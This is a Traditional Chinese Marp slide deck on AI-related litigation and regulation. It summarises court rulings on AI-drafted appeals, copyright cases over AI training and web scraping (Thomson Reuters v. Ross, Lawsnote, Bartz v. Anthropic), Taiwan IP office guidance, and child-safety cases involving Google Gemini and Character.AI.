<td data-sort-value="K4" style="background:#fc8;vertical-align:middle;text-align:center;" class="table-depends">High
</td>
<td data-sort-value="K5" style="background:#faa;vertical-align:middle;text-align:center;" class="table-failure">Extreme
</td></tr>
<tr>
<td style="text-align:right">可能 Possible&nbsp;
</td>
<td data-sort-value="K2" style="background:#cfc;vertical-align:middle;text-align:center;" class="table-yes2">Low
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
<td data-sort-value="K4" style="background:#fc8;vertical-align:middle;text-align:center;" class="table-depends">High
</td>
<td data-sort-value="K4" style="background:#fc8;vertical-align:middle;text-align:center;" class="table-depends">High
</td></tr>
<tr>
<td style="text-align:right">不太可能 Unlikely&nbsp;
</td>
<td data-sort-value="K2" style="background:#cfc;vertical-align:middle;text-align:center;" class="table-yes2">Low
</td>
<td data-sort-value="K2" style="background:#cfc;vertical-align:middle;text-align:center;" class="table-yes2">Low
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
<td data-sort-value="K4" style="background:#fc8;vertical-align:middle;text-align:center;" class="table-depends">High
</td></tr>
<tr>
<td style="text-align:right">罕見 Rare&nbsp;
</td>
<td data-sort-value="K2" style="background:#cfc;vertical-align:middle;text-align:center;" class="table-yes2">Low
</td>
<td data-sort-value="K2" style="background:#cfc;vertical-align:middle;text-align:center;" class="table-yes2">Low
</td>
<td data-sort-value="K2" style="background:#cfc;vertical-align:middle;text-align:center;" class="table-yes2">Low
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td></tr>
</tr>
<th>發生可能性 Likelihood
</th>
<th colspan="5">
</th></tr>
</tbody>
</table>

---

<!-- _class: section-title lead decision -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 -->

# 近期司法實務判決趨勢

> ***生成式AI可以生成文字，但未必寫得出一個合法的第三審上訴理由；可以協助撰稿，但不能取代當事人承擔訴訟行為。*** ***第三審所審查者，係原判決有無具體違背法令之情事，而非法律名詞的數量，亦非文字表面的專業法律用語。*** 法院固應辨識當事人之法律主張，惟無替當事人代為修正因使用生成式AI所產生之錯誤內容（例如虛構或錯誤引用事實、法源、裁判或卷證資料等AI幻覺）、補足欠缺卷證資料、或重構上訴理由之照料義務。從而，上訴書狀及上訴理由書縱疑似全部或部分使用生成式AI工具撰寫，仍不構成駁回上訴之理由，但若其未具體指摘原判決究有何違背法令之情事，致不足認已合法表明第三審上訴理由，法院應認其上訴不合法律上之程式，予以駁回。
> — 最高法院115年度台上字第3896號刑事判決 `2026.09`

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Thomson Reuters v. Ross判決簡介與相關評論](https://infolaw.iias.sinica.edu.tw/?p=5697) `2025.04` | [訓練AI的內容具有原創性 - 構成著作權侵害 - Thomson Reuters v. Ross Intelligence Inc. (3d Cir. 2026)](https://enpan.blogspot.com/2026/12/ai-thomson-reuters-v-ross-intelligence.html) `2026.12`" -->

# 爬蟲 — 著作權侵害？

![](https://mermaid.ink/svg/pako:eNpVkctOwkAYhV9l8q8gKQ32Ap1GmgBxhxviSutipAMlaWfMTBsvlI0rlUSNwbjwASTBjQtdaNSXgcJjGFowcXnyfedszgA63KNgQzfgJx2fiAi12i5DCKEGKqklJ1lOR-nrRXpzmb5cJ6ies3phz-eh5Ay1aRxRIYu5nI7uF28PG7lRaHMpi39zJSeZP4-Xk8f09m72_RTSkMsENXPeLBy0aI8EO0TSw2Im_9Maaw3Vak6Svl_Nvn4W44lPicd4ROX2kXDmnx-L6Wjt110GCvRE3wM7EjFVIKQiJKsIg9WWC5FPQ-qCjVxgNI4ECVxw2RAUOCZsn_Nw0xQ87vlgd0kgaQbBHsAp2EZFrWgGtizTNHHZ0hQ4A1vTLRWbZUMztrCh6yY2hgqcZ2tl1aoaGGNc1StY18xVg3r9iIvd_IXsjOEvsRmQuw)

<!-- https://mermaid.live/edit#pako:eNpVkctOwkAYhV9l8q8gKQ32Ap1GmgBxhxviSutipAMlaWfMTBsvlI0rlUSNwbjwASTBjQtdaNSXgcJjGFowcXnyfedszgA63KNgQzfgJx2fiAi12i5DCKEGKqklJ1lOR-nrRXpzmb5cJ6ies3phz-eh5Ay1aRxRIYu5nI7uF28PG7lRaHMpi39zJSeZP4-Xk8f09m72_RTSkMsENXPeLBy0aI8EO0TSw2Im_9Maaw3Vak6Svl_Nvn4W44lPicd4ROX2kXDmnx-L6Wjt110GCvRE3wM7EjFVIKQiJKsIg9WWC5FPQ-qCjVxgNI4ECVxw2RAUOCZsn_Nw0xQ87vlgd0kgaQbBHsAp2EZFrWgGtizTNHHZ0hQ4A1vTLRWbZUMztrCh6yY2hgqcZ2tl1aoaGGNc1StY18xVg3r9iIvd_IXsjOEvsRmQuw -->

***原告Thomson Reuters***：旗下有美國知名的Westlaw法學資料庫，對於資料庫內的法律意見（judicial opinions）加上要旨（headnotes）等，摘述該法律意見，且有進行著作權之註冊。

***被告Ross***：法律搜尋的新創公司，希望開發使用ML與AI的搜尋引擎。為訓練其模型，Ross曾向Thomson Reuters申請Westlaw的使用授權，但經Thomson Reuters拒絕。Ross因而轉向訴外人LegalEase，由LegalEase共提供25,000個內含法律問題與答案的備忘錄（memo）予Ross。

---

<!-- _class: section-title dense -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Thomson Reuters v. Ross判決簡介與相關評論](https://infolaw.iias.sinica.edu.tw/?p=5697) `2025.04` | [訓練AI的內容具有原創性 - 構成著作權侵害 - Thomson Reuters v. Ross Intelligence Inc. (3d Cir. 2026)](https://enpan.blogspot.com/2026/12/ai-thomson-reuters-v-ross-intelligence.html) `2026.12`" -->

# 爬蟲 — 著作權侵害？（續）

1. 直接著作權侵害 :o:

| | 要件 | 法院判斷 |
| --- | --- | --- |
| I | Ownership of a valid copyright<br>擁有有效的著作權 | :o: Thomson Reuters對「法院意見」並不擁有著作權，但其中註釋有其原創性（來自distilling / synthesizing / explaining） |
| II | Actual copying<br>確實的複製行為 | :o: 有複製用於訓練或驗證（training / validation） |
| III | Substantial similarity<br>實質相似性 | :o: 一般使用者（ordinary user）認為與受到著作權保護的作品為實質相似 |

---

<!-- _class: section-title dense -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Thomson Reuters v. Ross判決簡介與相關評論](https://infolaw.iias.sinica.edu.tw/?p=5697) `2025.04` | [訓練AI的內容具有原創性 - 構成著作權侵害 - Thomson Reuters v. Ross Intelligence Inc. (3d Cir. 2026)](https://enpan.blogspot.com/2026/12/ai-thomson-reuters-v-ross-intelligence.html) `2026.12`" -->

<style scoped>
ul {
  list-style-type: none;
}
</style>

# 爬蟲 — 著作權侵害？（續）

2. 合理使用抗辯 :x:

| | 要件 | 法院判斷 |
| --- | --- | --- |
| I | 使用的目的與性質 | :x: Ross的使用「轉化性（transformative）」很低，非合理使用 |
| II | 著作權作品的本質 | :o: headnotes屬公開內容，且需忠實呈現判決中的法律命題，可屬合理使用 |
| III | 被使用部分的數量與實質與著作權作品作為整體的關係 | :x: Ross重製個別headnotes全文，並直接用於訓練AI，非合理使用 |
| IV | 使用對於著作權作品的潛在市場的效果 | :x: Ross訓練出的AI直接與Westlaw平台競爭，也影響Thomson Reuters可以授權headnotes作為他人AI訓練資料，非合理使用 |

* PS. Thomson Reuters於`2020.05`提告，Ross於`2020.12`及在[官網公告](https://blog.rossintelligence.com/post/announcement)將於隔年1月停止服務

---

<!-- _class: section-title media media-right ratio-1x1 -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[智慧財產及商業法院114年度刑智上訴字第25號違反著作權法等案件、114年度重附民上字第3號刑事附帶民事訴訟事件新聞稿](https://www.judicial.gov.tw/tw/cp-1888-1660662-ecd75-1.html) `2026.12`" -->

# 爬蟲在台灣 — 第二審改判無罪，案件尚未確定

- ![](https://mermaid.ink/svg/pako:eNo1kL9OwzAYxF_l0ze1khvZjZ3EllqpFSsbE_ISNW5TKbGRScSfJBMLYqEMnXkBJrogngcCj4GaivF09zvprsGVywwqXBfuZpWnvoKLM20BAJajr4-H_rAfw2Qyb38e335f31tYjPrDvv_cjU-hBcxmc2j75933y1MLS22R4MZvM1SVrw3B0vgyPUpsjoTGKjel0ahAozV15dNCo7YdErxK7aVz5T_pXb3JUa3T4toMJqoGb1ExlgRC8kRyTiWLZSQJ3qHiNGBTLmXEEhHSaRzyjuD90EeDJBaUUhoKHolIMkHQZNvK-fPT-OGD7g_QfVbt)
- ## 二審判決結論
  - 刑事判決：本院撤銷第一審有罪判決，改判被告七法公司、郭〇〇、謝〇〇（以下合稱被告等）均無罪。
  - 刑事附民判決：本院撤銷第一審所為法源公司勝訴部分之判決【即命被告等連帶給付法源公司新臺幣（下同）1億545萬1,644元本息及就該部分宣告假執行，並禁止被告等重製及命其等銷毀相關電磁紀錄】，改判駁回法源公司該部分在第一審之訴及假執行之聲請；及維持第一審所為法源公司敗訴部分之判決，駁回其上訴。

<!-- https://mermaid.live/edit#pako:eNo1kL9OwzAYxF_l0ze1khvZjZ3EllqpFSsbE_ISNW5TKbGRScSfJBMLYqEMnXkBJrogngcCj4GaivF09zvprsGVywwqXBfuZpWnvoKLM20BAJajr4-H_rAfw2Qyb38e335f31tYjPrDvv_cjU-hBcxmc2j75933y1MLS22R4MZvM1SVrw3B0vgyPUpsjoTGKjel0ahAozV15dNCo7YdErxK7aVz5T_pXb3JUa3T4toMJqoGb1ExlgRC8kRyTiWLZSQJ3qHiNGBTLmXEEhHSaRzyjuD90EeDJBaUUhoKHolIMkHQZNvK-fPT-OGD7g_QfVbt -->

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[智慧財產及商業法院114年度刑智上訴字第25號違反著作權法等案件、114年度重附民上字第3號刑事附帶民事訴訟事件新聞稿](https://www.judicial.gov.tw/tw/cp-1888-1660662-ecd75-1.html) `2026.12`" -->

# 爬蟲在台灣 — 第二審改判無罪，案件尚未確定（續）

## 刑事案件概要

1. 起訴（含檢察官更正）意旨略以：被告郭〇〇、謝〇〇共同創辦被告七法公司，以「Lawsnote七法」品牌經營法學資料庫（下稱七法法學資料庫），提供法律資訊網路搜尋服務。107年至108年間，被告謝〇〇以自行撰寫之6支爬蟲程式，自法源公司經營之「法源法律網」複製、下載法規沿革98,068筆（下稱系爭法規沿革）、法規內容102,520筆及法規附件130,936筆，合計331,524筆法規資料之電磁紀錄（以下合稱系爭法規電磁紀錄），供七法法學資料庫使用。檢察官認「法源法律網」之系爭法規沿革為受著作權法保護之編輯著作，因認被告郭〇〇、謝〇〇所為，共同涉犯著作權法第91條第2項意圖銷售而擅自以重製方法侵害他人著作財產權罪及刑法第359條無故取得他人電腦電磁紀錄罪等罪嫌，被告七法公司並應依著作權法第101條第1項規定負法人刑責。
2. 第一審判決被告等有罪，被告等均不服，向本院提起上訴。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[智慧財產及商業法院114年度刑智上訴字第25號違反著作權法等案件、114年度重附民上字第3號刑事附帶民事訴訟事件新聞稿](https://www.judicial.gov.tw/tw/cp-1888-1660662-ecd75-1.html) `2026.12`" -->

# 爬蟲在台灣 — 第二審改判無罪，案件尚未確定（續）

## 刑事判決理由摘要：著作權法第91條第2項部分

著作權法第7條第1項所定編輯著作，須就資料之選擇及編排具有創作性。判斷創作性，應審查資料之選擇及編排所形成的整體表達，是否足以表現編輯者最低程度之創意，不能僅以蒐集、查證資料所投入的時間、勞力、成本或專業程度為斷。

***法規沿革***之功能本在呈現法規之制定、修正、增訂、廢止、施行等歷程，其記載之發文機關、日期、字號、修正或增訂條文、施行日期、法規名稱及主管機關變更等事項，主要源自客觀法規資訊，相關資料之選擇及編排，受限於法規效力、法律異動、既存規範關係、編輯規則、法規資料庫查詢功能等事項，***縱法源公司曾投入相當人力、成本建置系爭法規沿革***，此等專業查核及功能導向之資料整理，仍在確認既存之客觀法規資訊，***尚不足認其於資料之選擇及編排所形成之整體表達，具有最低程度創意之創作性***。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[智慧財產及商業法院114年度刑智上訴字第25號違反著作權法等案件、114年度重附民上字第3號刑事附帶民事訴訟事件新聞稿](https://www.judicial.gov.tw/tw/cp-1888-1660662-ecd75-1.html) `2026.12`" -->

# 爬蟲在台灣 — 第二審改判無罪，案件尚未確定（續）

## 刑事判決理由摘要：刑法第359條部分

被告謝〇〇以爬蟲程式大量取得系爭法規電磁紀錄，再轉存於七法法學資料庫，綜合其取得方式、數量、用途及當時授權範圍，已逾越法源公司容許之利用範圍，涉及刑法第359條所稱「無故取得」他人電磁紀錄之行為，該行為須致生損害於公眾或他人，始構成犯罪。

法源公司對法源法律網伺服器內儲存之系爭法規電磁紀錄，固有內部管理、維護及依會員等級設定存取權限，限制他人取得、利用之利益。惟***該電磁紀錄內容均是依法公開且可由公眾取得之法規及相關法制資訊，不得僅因法源公司投入人力及成本為蒐集、整理，即認其對可由公眾取得及利用之外部公開法規資訊，享有排他利益***。又***卷內並無證據可證明***被告謝〇〇***以爬蟲程式爬取資料，曾造成法源法律網伺服器異常負載、服務中斷、資料存取受阻、資料遭刪除或變更，或影響一般使用者正常查詢***。是檢察官所提證據仍不足以證明被告謝〇〇逾越授權範圍取得系爭法規電磁紀錄之行為，使法源公司對特定電磁紀錄之支配、控制受到何種具體減損，或已對公眾造成何種實際損害。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[智慧財產及商業法院114年度刑智上訴字第25號違反著作權法等案件、114年度重附民上字第3號刑事附帶民事訴訟事件新聞稿](https://www.judicial.gov.tw/tw/cp-1888-1660662-ecd75-1.html) `2026.12`" -->

# 爬蟲在台灣 — 第二審改判無罪，案件尚未確定（續）

## 刑事判決理由摘要：刑法第359條部分（續）

至於被告七法公司因被告謝〇〇所為取得系爭法規電磁紀錄，而節省建置成本或與法源公司形成市場競爭，是否涉及公平交易法第25條所規範之不公平競爭行為，乃法源公司得否另循民事訴訟程序請求救濟之問題，亦不能據此推認成立刑法第359條所要求之損害結果要件。

綜上所述，檢察官所提證據不足以證明系爭法規沿革具有創作性，亦不足以證明被告謝〇〇取得系爭法規電磁紀錄之行為，已致生損害於公眾或他人。因此，本院撤銷第一審有罪判決，改諭知被告等均無罪。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Hidden Airtag reveals Amazon is trashing rare books to train AI](https://arstechnica.com/tech-policy/2026/08/hidden-airtag-reveals-amazon-is-trashing-rare-books-to-train-ai/) `2026.08` | [買書、拆書、絞碎：AI公司為何要大量銷毀二手書？](https://vocus.cc/article/6aa65b07fd8978000105c3b6) `2026.09`" -->

# 訓練 — 使用書籍訓練AI

過去半年多來，英國、愛爾蘭、美國、澳洲的獨立二手書商陸續發現同一件怪事：訂單量暴增，買家不太議價（對價格的敏感度顯低於一般二手書買家）、選書毫無主題邏輯（通常不挑主題、作者或類型），且最終配送地址常常指向同一批倉庫。書商推測目的不是收藏或轉售，而是要拿去餵模型。

![](https://mermaid.ink/svg/pako:eNo1kE1LAkEch7_K8D-v287urLMNIWinoC4dczxsOr6AuxPTSuULGJEhSp66ZN2DQsJDifRxmsFOfYXYlY4_fjzP4elBVdYEMKi35UW1GaoEHR7zGCGEimUO3-upGU_MfKUfRhwqKJcr9Dlslp968WGmd3rxuHeqdgo_w-vN8kU_vevnIYc-KpU5FKOwK2M9HOv1K4fK1llCOTtTmMnIzFe_XxNzf2NmsxTaT6EDffumZ6sMAAsaqlUDlqiOsCASKgrTCb1UxiFpikhwYIhDLDqJCtsceDwAC87C-ETK6J9UstNoAquH7XORncB6cAkMY9fGTp7mfUqoQx0PW3AFzPUCGwcUk12H0MDHfn5gQTfzObbvk8Ah1CUe8UhALBC1ViLV0bZiFnPwByeUfM0)

<!-- https://mermaid.live/edit#pako:eNo1kE1LAkEch7_K8D-v287urLMNIWinoC4dczxsOr6AuxPTSuULGJEhSp66ZN2DQsJDifRxmsFOfYXYlY4_fjzP4elBVdYEMKi35UW1GaoEHR7zGCGEimUO3-upGU_MfKUfRhwqKJcr9Dlslp968WGmd3rxuHeqdgo_w-vN8kU_vevnIYc-KpU5FKOwK2M9HOv1K4fK1llCOTtTmMnIzFe_XxNzf2NmsxTaT6EDffumZ6sMAAsaqlUDlqiOsCASKgrTCb1UxiFpikhwYIhDLDqJCtsceDwAC87C-ETK6J9UstNoAquH7XORncB6cAkMY9fGTp7mfUqoQx0PW3AFzPUCGwcUk12H0MDHfn5gQTfzObbvk8Ah1CUe8UhALBC1ViLV0bZiFnPwByeUfM0 -->

多位受訪書商認為，這種採購模式與AI訓練資料需求相符，但由於交易平台會替買家匿名，實際買家身分過去多半未被證實，直到這次AirTag追蹤，外界才首次較具體地掌握這批匿名收購書籍的實際流向——不過這仍只能證明書被送進了Amazon的拆書掃描設施，無法直接證明這些內容最終被用於哪一個AI模型的訓練。

---

<!-- _class: section-title  -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Hidden Airtag reveals Amazon is trashing rare books to train AI](https://arstechnica.com/tech-policy/2026/08/hidden-airtag-reveals-amazon-is-trashing-rare-books-to-train-ai/) `2026.08` | [買書、拆書、絞碎：AI公司為何要大量銷毀二手書？](https://vocus.cc/article/6aa65b07fd8978000105c3b6) `2026.09`" -->

# 訓練 — 使用書籍訓練AI（續）

為什麼是「書」？答案跟AI產業的「模型崩潰（model collapse）」有關。生成式AI爆紅之後，網路上充斥著愈來愈多AI生成的文字，如果AI公司繼續拿這些「AI產出」去訓練下一代AI，品質會一代不如一代。於是，AI實驗室開始把腦筋動到較早出版的紙本書上。

> :information_source: ***[Model Collapse]((https://en.wikipedia.org/wiki/Model_collapse))***
> In AI, "model collapse" is the degradation of machine learning models from uncurated synthetic data, or from training on the outputs of another model, such as prior versions of itself.

為什麼要把書拆開、切掉書脊？因為這樣掃描較快、成本較低。相較於小心翼翼地翻頁掃描、再把書復原，直接切開書脊、把散頁送進高速進紙掃描器，效率高出許多。代價則是，原本的實體書再也回不去了。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Hidden Airtag reveals Amazon is trashing rare books to train AI](https://arstechnica.com/tech-policy/2026/08/hidden-airtag-reveals-amazon-is-trashing-rare-books-to-train-ai/) `2026.08` | [買書、拆書、絞碎：AI公司為何要大量銷毀二手書？](https://vocus.cc/article/6aa65b07fd8978000105c3b6) `2026.09`" -->

# 訓練 — 使用書籍訓練AI（續）

這股「拆書潮」跟AI公司Anthropic的一樁訴訟（Bartz v. Anthropic）有直接關係，但那份判決其實包含三個各自獨立的認定：
1. ***訓練AI本身***：用合法取得的書籍訓練Claude屬於「非常具轉化性」的***合理使用***。
2. ***買來的紙本書掃描後銷毀***：Anthropic將自行購買的紙本書掃描成數位檔、供內部研究圖書館使用，並在過程中銷毀原書，這種「1:1格式轉換」可屬***合理使用***——關鍵理由是沒有創造額外副本，原本一份實體書，變成一份數位檔，數量未增加，也未對外流通。
3. ***盜版電子書***：Anthropic另下載了超過700萬本來自「影子圖書館」的盜版電子書，此***不屬於合理使用***。（此部分雙方達成15億美元的和解協議，是美國史上最大宗的公開版權和解案）

換句話說，法院並未全面宣告「AI公司買書、掃描、訓練、銷毀」整套流程合法，而是針對Anthropic過去特定行為做出區分：合法取得的書籍，拿去訓練和格式轉換都站得住腳；但用盜版取得書籍，無論後續怎麼用都不行。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[經濟部智財局 電子郵件1120317 函釋](https://www.tipo.gov.tw/tw/copyright/692-16884.html) `2023.03`" -->

# 訓練 — 使用藝術家作品訓練AI

1. 藝術家之作品如具有「原創性（非抄襲他人之獨立創作）」及「創作性（具有基本的創意程度）」，則屬於受著作權法（下稱本法）保護之「美術著作」，所詢***訓練AI利用藝術家未授權著作內容產生出大量相同風格之圖片***，在其蒐集訓練資料之過程中，可能會***涉及「重製」*** 藝術家著作之行為，若無本法第44條至第65條合理使用規定之情形，如未取得著作財產權人之同意或授權，即逕行利用，有可能構成侵害著作財產權之行為，而須負民、刑事責任（本法第84條及第91條參照）。
2. 又有關***藝術生成工具在學習後產出「相同風格」之圖片***，由於其僅係利用AI技術產生之成果，無人類精神之創作，並***不受著作權所保護***。不論係AI程式之擁有者或利用該AI技術之人，均無法主張係該自動生成圖片之著作權人。
3. 因最近知名之AI藝術生成工具如Midjourney、Dall-E及Stable Diffusion等，均係由外國公司所提供之服務，據了解，目前已有權利人於美國、英國向該等公司提起著作權侵害訴訟，未來可關注國際相關案件發展情形，作為我國參考，併參。
4. 由於著作權係屬私權，個案情形是否有侵害著作權？如有爭議，仍應由司法機關就個案具體事實調查證據認定之。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[經濟部智財局 生成式人工智慧著作權指引 v1.0](https://www.tipo.gov.tw/tw/tipo1/891-105843.html) `2026.12`" -->

<style scoped>
ul {
  list-style-type: none;
}
</style>

# 整合 — 生成式AI服務提供者

## 生成式AI之訓練階段（如有）

1. 利用他人著作訓練生成式AI模型是否屬合理使用尚不明確，建議優先考量***取得授權***
2. 合法訓練資料之來源建議：<br>(1) 無須取得授權的資料 (2) 取得授權之資料 (3) 政府開放資料

* :handshake: TW：金融大語言模型（FinLLM）、保險大語言模型（InsurLLM）

-

## 生成式AI內容生成階段

1. 生成內容可能產生的著作權風險：實質近似之侵權風險
2. 降低著作權侵權風險的措施：<br>(1) 訂定適當***使用者條款*** (2) 建立***過濾機制***等技術措施 (3) 建置***侵權應對措施***及回報機制

---

<!-- _class: section-title faq -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[經濟部智財局 生成式人工智慧著作權指引 v1.0](https://www.tipo.gov.tw/tw/tipo1/891-105843.html) `2026.12`" -->

# 使用 — 生成式AI使用者

## 使用生成式AI時，如何降低侵權風險與維護自身權益？

1. 確認生成式AI服務之使用條款或相關政策
   1. 生成內容的使用範圍、限制及法律責任承擔等
   2. 留意免費版與付費版服務的規定差異（如是否得商用、是否將用於訓練）
2. 優先選用訓練資料來源均屬合法、承諾願為客戶擔保法律責任之生成式AI服務，以降低法律風險
3. 避免要求生成式AI生成與既有著作相似的內容
4. 保留生成過程的紀錄
   1. prompt
   2. 生成式AI生成結果
   3. 生成時間 
   4. 後續反覆編輯或修正之歷程

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[經濟部智財局 電子郵件1151028b 函釋](https://www.tipo.gov.tw/tw/copyright/692-99918.html) `2026.10`" -->

# 使用 — 以AI翻譯外文書籍輔助閱讀

1. 所詢***將受著作權保護之英文書籍原文，上傳至生成式AI平台並請AI翻譯之行為***，於提供書籍原文至AI平台之過程中，會***涉及「重製」*** 他人著作之行為；而***將書籍原文翻譯成中文***，則***涉及「改作」*** 他人著作之行為。由於重製權及改作權均為著作財產權人專有之權利（著作權法第3條第1項第5款及第11款、第22條、第28條參照），除有符合著作權法（下稱本法）第44條至第65條所定之合理使用情形外，***原則上應取得該書籍著作財產權人之同意或授權***，始得為之。
2. 依本法第51條規定，供個人或家庭為非營利之目的，在合理範圍內，得利用圖書館及非供公眾使用之機器重製已公開發表之著作；是否屬於前述之「合理範圍」，則須依本法第65條第2項所定4款要件（利用之目的及性質、著作之性質、所利用之質量及其在整個著作所占之比例、利用結果對著作潛在市場與現在價值之影響）綜合判斷。又依本法第63條第2項規定，依第51條規定得利用他人著作者，得改作該著作。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[經濟部智財局 電子郵件1151028b 函釋](https://www.tipo.gov.tw/tw/copyright/692-99918.html) `2026.10`" -->

# 使用 — 以AI翻譯外文書籍輔助閱讀（續）

3. 因此，所詢為供個人學習與研究之非營利目的，將合法取得之原文書籍內容分次使用生成式AI協助翻譯輔助個人閱讀、學習，如個案上符合前開規定，則有依本法第51條、第63條規定主張合理使用之空間。惟就所詢***長期累積翻譯完整本書籍***之情形，因***所利用書籍之比例已達全部，而非僅針對閱讀理解上有困難之特定段落、句子或文法概念，節錄部分範圍請AI協助翻譯、解釋***，是否屬於合理範圍，如發生爭議，仍應由司法機關於具體個案認定，***建議您避免將整本書籍逐字全部上傳***。
4. 另部分平台之使用條款載明會預設將使用者輸入之內容納入AI模型訓練等用途，並通常提供相關設定或退出機制，由於將他人著作提供生成式AI訓練是否符合合理使用，國際間尚無定論，***建議您留意生成式AI使用條款之政策及設定***，以避免不必要之法律紛爭。
5. 由於著作權係屬私權，所詢之利用行為是否構成合理使用？有無侵害著作權之情事？如有爭議，仍應由司法機關依具體個案調查事實證據認定之。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Google to pay $1 billion, let schools opt out of AI mode in FTC settlement](https://www.reuters.com/business/google-pay-1-billion-let-schools-opt-out-ai-mode-ftc-settlement-2026-12-16/) `2026.12` | [Google涉嫌未經家長同意為兒童啟用Gemini，將支付10億美元與FTC和解](https://www.ithome.com.tw/news/181409) `2026.12`" -->

<style scoped>
blockquote {
  font-size: 0.9em;
}
</style>

# 使用 — 未成年人保護

美國聯邦交易委員會（FTC）2026年12月16日宣布，Google同意支付10億美元（相關和解命令仍待法院核准），以和解該公司涉嫌在未取得家長同意的情況下，預設為13歲以下兒童啟用Gemini聊天機器人及相關搜尋功能的指控，Google也將允許家長及學校關閉搜尋服務中的AI功能。

> We've heard clearly from educators, parents, and policymakers that schools and families want more control over AI products for students. Today, based on their feedback, and following an agreement with the FTC, we're giving schools and families more control.
> — [Google](https://blog.google/products-and-platforms/products/education/ai-products-controls/) `2026.12`

FTC表示，Google為搶占其他AI業者尚未鎖定的兒童市場，於2025年5月***無視內部員工的警告***，直接將原供青少年使用的Gemini版本開放給13歲以下兒童，***未加入額外的安全防護措施***，也***未明確告知家長該服務將被預設啟用***。而Google的內部測試顯示，該版本允許兒童取得有關電子菸及性行為等資訊。

***FTC強調，應由家長而非科技業者決定兒童「何時」及「如何」與強大的新興技術互動***。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Google and AI startup to settle lawsuits alleging chatbots led to teen suicide](https://www.theguardian.com/technology/2026/jan/08/google-character-ai-settlement-teen-suicide) `2026.01` | [美14歲少年疑因沉迷與AI聊天導致自殺 母提告控科技公司過失致死](https://news.pts.org.tw/article/720988) `2024.10`" -->

<style scoped>
blockquote {
  font-size: 0.9em;
}
</style>

# 使用 — 輕生

來自美國Florida州的14歲少年Sewell Setzer III日前自殺身亡，而他在生前的最後幾個月，每天都花數小時使用「Character.AI」，與一個以《冰與火之歌》角色Daenerys為原型打造的AI聊天機器人交談，Setzer對該機器人發展出緊密的情感依戀，除更新生活外，雙方對話亦出現浪漫與性的成分。

即便每個Character.AI機器人的聊天室中都有***加註警語***「請記住：角色說的所有話都是編造的」，但Setzer的母親認為，AI聊天機器人服務危險且未經測試，且在欠缺充分保護措施下，透過蒐集青少年使用者數據、引導進行親密對話，使其上癮。（本案已和解，金額未公開）

> No provider or user of an interactive computer service shall be treated as the publisher or speaker of any information provided by another information content provider. 
> — Section 230 of the Communications Act of 1934 (47 U.S.C. §230)

過去社群媒體受美國Communications Act第230條保護，平台可免於對使用者發布的內容負責；不過***當平台涉及AI生成內容且對使用者造成實際傷害，建構技術的科技公司該負多大的責任***，已成最新爭論焦點。

---

<!-- _class: section-title figure -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[Building a Multi‑Agent NLQ System: Architecture, Foundations, and Framework Selection — part 1](https://medium.com/@laith.hanthel/building-a-multi-agent-nlq-system-architecture-foundations-and-framework-selection-part-1-8affd7fd6d46) `2025.03`" -->

# 使用 — Multi‑Agent System

![h:580](https://miro.medium.com/v2/resize:fit:1400/format:webp/1*7YU60SVH6VXdk_-FLO0HNA.png)

---

<!-- _class: section-title cards -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->

# 使用 — 實戰演練 :speech_balloon:

## 分組

待釐清前提：至多可提出3個問題
風險辨識：嚴重程度、發生可能性
治理：貴單位建議（法務 / 法遵 / 稽核 / 風控）

* **整合內部系統**

  ***公司*** :left_right_arrow: AI提供商
  
